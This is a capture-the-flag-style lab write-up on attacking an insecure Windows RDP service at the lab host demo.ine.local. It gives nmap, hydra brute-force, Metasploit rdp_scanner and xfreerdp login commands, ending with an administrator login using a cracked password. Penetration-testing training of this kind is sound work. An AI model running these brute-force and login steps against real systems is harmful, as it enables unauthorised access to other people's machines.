# Windows: Insecure RDP Service

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machines will be accessible at **demo.ine.local** running a vulnerable RDP service.

**Objective:** To fingerprint the running RDP service, then exploit the vulnerability using the appropriate method and retrieve the flag!.

**Note:** rdesktop will not work on this setup as it does not support NLA. Please use xfreerdp to connect to the RDP server.

**Dictionaries to use:**

* /usr/share/metasploit-framework/data/wordlists/common\_users.txt
* /usr/share/metasploit-framework/data/wordlists/unix\_passwords.txt

## Tools

The best tools for this lab are:

* Nmap
* searchsploit
* msfconsole
* xfreerdp

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (108).png" alt=""><figcaption></figcaption></figure>

```sh
hydra -L /usr/share/wordlists/metasploit/common_users.txt -P /usr/share/wordlists/metasploit/unix_passwords.txt rdp://demo.ine.local -t 64 -s 3333
```

<figure><img src="../../../../../.gitbook/assets/image (110).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use auxiliary/scanner/rdp/rdp_scanner
set rhost demo.ine.local
set rport 3333
run
```

<figure><img src="../../../../../.gitbook/assets/image (109).png" alt=""><figcaption></figcaption></figure>

```sh
xfreerdp /u:administrator /p:qwertyuiop /v:demo.ine.local:3333
```

<figure><img src="../../../../../.gitbook/assets/image (111).png" alt=""><figcaption></figcaption></figure>
